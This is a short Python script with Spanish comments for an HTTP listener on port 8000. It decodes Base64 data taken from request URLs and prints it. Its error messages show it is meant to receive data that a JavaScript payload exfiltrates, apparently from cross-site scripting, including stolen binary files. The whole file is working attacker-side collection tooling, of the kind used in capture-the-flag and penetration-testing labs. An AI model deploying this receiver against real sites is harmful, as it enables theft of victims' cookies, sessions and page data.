from http.server import BaseHTTPRequestHandler, HTTPServer
import base64, binascii, urllib.parse,signal,sys

def exit_handler(sig, frame):
	sys.exit(1)
	
#evento para controlar la salida de la aplicacion con Ctrl+C
signal.signal(signal.SIGINT, exit_handler)

class SimpleHTTPRequestHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        b64_string = self.path[1:].strip()
        if not b64_string:
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"Servidor activo")
            return

        print(f"\n[+] Petición GET recibida desde {self.client_address}")
        #print(f"[+] Datos en Base64 recibidos por URL: {b64_string}")

        try:
            # Correge posible falta de padding (=) en la URL
            missing_padding = len(b64_string) % 4
            if missing_padding:
                b64_string += '=' * (4 - missing_padding)

            decoded_data = base64.b64decode(b64_string).decode('utf-8')
            #decoded_data = urllib.parse.unquote(base64.b64decode(b64_string).decode('utf-8')) --> texto decodificado para URL encode
            print("[+] Datos decodificados:\n")
            print(decoded_data)
            print("-" * 40)
            
        except binascii.Error as e:
            print(f"[-] ERROR DE BASE64: La cadena recibida no tiene un formato Base64 válido.")
            print(f"    Sugerencia: Revisa si el JavaScript modificó la cadena o si la transmisión cortó caracteres.")

        except UnicodeDecodeError as e:
            print(f"[-] ERROR DE TEXTO: El Base64 se decodificó correctamente, pero el resultado no es texto plano (UTF-8).")
            print(f"    Sugerencia: Si estás exfiltrando un archivo binario (imagen/PDF), guárdalo directamente como bytes.") 
        
        self.send_response(200)
        self.end_headers()

def run(server_class=HTTPServer, handler_class=SimpleHTTPRequestHandler, port=8000):
    server_address = ('', port)
    httpd = server_class(server_address, handler_class)
    print(f"Starting server on port {port}")
    httpd.serve_forever()

if __name__ == "__main__":
    run()
